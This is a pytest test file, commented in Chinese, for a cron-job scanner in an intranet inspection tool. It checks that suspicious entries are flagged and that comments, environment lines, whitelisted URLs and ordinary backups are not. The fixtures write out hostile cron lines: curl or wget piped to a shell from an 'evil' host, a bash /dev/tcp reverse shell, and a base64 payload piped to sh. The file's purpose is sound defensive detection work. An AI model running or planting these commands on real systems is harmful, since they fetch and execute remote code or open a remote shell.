"""cron_scan：定时任务里的可疑命令。

四个内置模式各有用例，另外锁住三条"不报"的行为：注释行、环境变量行、
命中放行名单。误报控制跟检出一半重要 —— 一台机器刷出几十条噪声之后，
没人会再点开告警。
"""

from __future__ import annotations

from pathlib import Path

import pytest

from intranet_inspection.context import Context
from intranet_inspection.checks.cron_scan import CronScan, CronScanParams, iter_cron_files

#: 从 `rules/builtin.yaml` 读，**不再手抄一份**。
#:
#: 手抄的代价已经付过一次：yaml 里 wget 模式改成 `wget\s+.*\|\s*(ba)?sh` 之后，
#: 这份硬编码还留着旧的 `-O\s*-\s*\|`，于是测试和配置各测各的 ——
#: 和当初 `sudo_failure` 的 `group_by` 脱节是同一类问题。
def _cron_patterns() -> list[str]:
    import yaml

    path = Path(__file__).resolve().parents[1] / "rules" / "builtin.yaml"
    rules = yaml.safe_load(path.read_text(encoding="utf-8"))["rules"]
    rule = next(r for r in rules if r["id"] == "cron_suspicious")
    return list(rule["params"]["patterns"])


PATTERNS = _cron_patterns()


def _run(make_reader, files, **kwargs):
    """返回 (checker, findings)。**只建一个实例** —— 建两个会让断言查的是没跑过的那个。"""
    params = CronScanParams(
        paths=kwargs.pop("paths", ["/etc/crontab"]),
        patterns=kwargs.pop("patterns", PATTERNS),
        **kwargs,
    )
    checker = CronScan(params)
    reader = make_reader(files)
    return checker, checker.run(Context(reader=reader, dry_run=True))


def test_curl_pipe_sh_detected(make_reader):
    text = "*/5 * * * * root curl -s http://evil/x.sh | bash\n"
    checker, findings = _run(make_reader, {"/etc/crontab": text})

    assert len(findings) == 1
    f = findings[0]
    assert f.rule_id == "cron_suspicious"
    assert f.level.value == "high"
    assert f.evidence.is_complete()
    assert f.evidence.locations == ["/etc/crontab:1"]
    assert "curl" in f.evidence.raw_lines[0]
    assert f.evidence.reproduce == "sed -n '1p' /etc/crontab"


def test_wget_pipe_detected(make_reader):
    r"""builtin 的 wget 模式是 ``-O\s*-\s*\|``，只认 ``-O - | sh`` 这种紧贴写法。"""
    text = "0 3 * * * root wget -O - | sh\n"
    _, findings = _run(make_reader, {"/etc/crontab": text})
    assert len(findings) == 1


def test_builtin_wget_pattern_catches_url_between(make_reader):
    r"""``wget -q -O - http://x | sh`` 必须命中（**原缺口的回归**）。

    早期规则写的是 ``wget\s+.*-O\s*-\s*\|``：``.*`` 会把 URL 一起吃掉、
    回头再找 ``-O`` 已经没有了，于是这种最常见的写法反而不命中。
    这条用例当时**故意断言"抓不到"**来锁住缺口；A 在 2026-11-12 的
    `1080733` 里把规则改成 ``wget\s+.*\|\s*(ba)?sh``，遂改为断言命中。
    """
    text = "0 3 * * * root wget -q -O - http://evil/y | sh\n"
    _, findings = _run(make_reader, {"/etc/crontab": text})
    assert len(findings) == 1
    assert "wget" in findings[0].evidence.raw_lines[0]


def test_dev_tcp_reverse_shell_detected(make_reader):
    text = "* * * * * root bash -i >& /dev/tcp/10.0.0.9/4444 0>&1\n"
    _, findings = _run(make_reader, {"/etc/crontab": text})
    assert len(findings) == 1
    assert "/dev/tcp/" in findings[0].evidence.config_ref


def test_base64_payload_detected(make_reader):
    text = "*/10 * * * * root echo aGVsbG8= | base64 -d | sh\n"
    _, findings = _run(make_reader, {"/etc/crontab": text})
    assert len(findings) == 1


def test_comment_line_ignored(make_reader):
    """``# curl ... | sh`` 是运维笔记，报了只会训练人忽略告警。"""
    text = "# curl http://old/x.sh | sh  ← 旧的，已删\n0 4 * * * root /usr/local/bin/backup\n"
    _, findings = _run(make_reader, {"/etc/crontab": text})
    assert findings == []


def test_env_assignment_ignored(make_reader):
    text = "SHELL=/bin/bash\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin\n"
    _, findings = _run(make_reader, {"/etc/crontab": text})
    assert findings == []


def test_ignore_patterns_whitelist(make_reader):
    text = "*/5 * * * * root curl -s http://mirror/ok.sh | bash\n"
    _, findings = _run(
        make_reader,
        {"/etc/crontab": text},
        ignore_patterns=[r"mirror/ok\.sh"],
    )
    assert findings == []


def test_directory_is_expanded(make_reader):
    files = {
        "/etc/cron.d/backup": "0 2 * * * root /usr/local/bin/backup\n",
        "/etc/cron.d/evil": "*/1 * * * * root curl http://e/z.sh | sh\n",
    }
    _, findings = _run(make_reader, files, paths=["/etc/cron.d"])
    assert [f.subject.split(":")[0] for f in findings] == ["/etc/cron.d/evil"]


def test_multiple_paths(make_reader):
    files = {
        "/etc/crontab": "*/1 * * * * root curl http://a/1.sh | sh\n",
        "/var/spool/cron/root": "*/1 * * * * root /dev/tcp/1.2.3.4/80\n",
    }
    _, findings = _run(make_reader, files, paths=["/etc/crontab", "/var/spool/cron"])
    assert len(findings) == 2


def test_missing_paths_do_not_raise(make_reader):
    _, findings = _run(make_reader, {}, paths=["/etc/crontab", "/nope"])
    assert findings == []


def test_invalid_regex_raises_loudly():
    """配置写错一个括号就静默 0 命中 —— 等于把这一项关掉，必须当场炸。"""
    with pytest.raises(ValueError, match="正则无法编译"):
        CronScan(CronScanParams(paths=["/etc/crontab"], patterns=["(unclosed"]))
    with pytest.raises(ValueError, match="ignore_patterns"):
        CronScan(CronScanParams(paths=["/etc/crontab"], patterns=[], ignore_patterns=["*bad"]))


def test_no_patterns_yields_nothing(make_reader):
    text = "*/5 * * * * root curl http://e/x.sh | sh\n"
    _, findings = _run(make_reader, {"/etc/crontab": text}, patterns=[])
    assert findings == []


def test_max_per_file_truncates(make_reader):
    lines = "".join(f"*/{i} * * * * root curl http://e/{i}.sh | sh\n" for i in range(1, 26))
    checker, findings = _run(make_reader, {"/etc/crontab": lines}, max_per_file=5)
    assert len(findings) == 5
    assert checker.truncated_files["/etc/crontab"] > 0


def test_fingerprint_distinguishes_lines(make_reader):
    text = "*/1 * * * * root curl http://a/1.sh | sh\n*/2 * * * * root curl http://a/2.sh | sh\n"
    _, findings = _run(make_reader, {"/etc/crontab": text})
    assert len({f.fingerprint for f in findings}) == 2


def test_iter_cron_files_handles_file_and_dir(make_reader):
    files = {"/etc/crontab": "x", "/etc/cron.d/a": "x", "/etc/cron.d/b": "x"}
    reader = make_reader(files)
    assert list(iter_cron_files(reader, ["/etc/crontab"])) == ["/etc/crontab"]
    assert list(iter_cron_files(reader, ["/etc/cron.d"])) == ["/etc/cron.d/a", "/etc/cron.d/b"]


def test_rule_id_override(make_reader):
    text = "*/1 * * * * root curl http://a/1.sh | sh\n"
    checker = CronScan(CronScanParams(paths=["/etc/crontab"], patterns=PATTERNS, rule_id="custom_cron"))
    findings = checker.run(Context(reader=make_reader({"/etc/crontab": text}), dry_run=True))
    assert findings[0].rule_id == "custom_cron"


# ------------------------------------------------ 行为契约（不是"配置与测试一致"）
#
# 上面把 `PATTERNS` 改成从 `builtin.yaml` 读，解决了"测试与配置脱节"；
# 但它自己带来一个反向风险（A 与 C 都提过）：**yaml 改错了，测试跟着错，一样全绿** ——
# 读 yaml 只能证明"两边一致"，证明不了"规则是对的"。
#
# 所以这里补一组**行为要求**：不管 yaml 怎么写，下面这几类命令必须命中、
# 下面这几类必须不命中。yaml 里的正则被改坏，这组会红。

_MUST_DETECT = [
    "*/5 * * * * root curl -s http://evil/x.sh | bash",
    "0 3 * * * root wget -q -O - http://evil/y | sh",
    "* * * * * root bash -i >& /dev/tcp/10.0.0.9/4444 0>&1",
    "*/10 * * * * root echo aGVsbG8= | base64 -d | sh",
]

_MUST_NOT_DETECT = [
    "0 2 * * * root /usr/local/bin/backup --full",
    "*/5 * * * * root /usr/bin/find /tmp -type f -mtime +7 -delete",
    "0 4 * * * root /usr/bin/rsync -a /data/ /backup/",
]


def test_builtin_patterns_detect_required_cases():
    r"""行为要求：这四类必须命中（与 yaml 的写法无关，验的是**检出能力**）。"""
    import re

    compiled = [re.compile(p, re.IGNORECASE) for p in _cron_patterns()]
    missed = [line for line in _MUST_DETECT if not any(p.search(line) for p in compiled)]
    assert missed == [], f"这些命令必须被内置规则命中，实际漏了：{missed}"


def test_builtin_patterns_ignore_benign_cases():
    """对照组：正常的运维任务不能被误报。误报多了，运维就把规则关了。"""
    import re

    compiled = [re.compile(p, re.IGNORECASE) for p in _cron_patterns()]
    false_alarms = [line for line in _MUST_NOT_DETECT if any(p.search(line) for p in compiled)]
    assert false_alarms == [], f"这些正常任务被误报了：{false_alarms}"
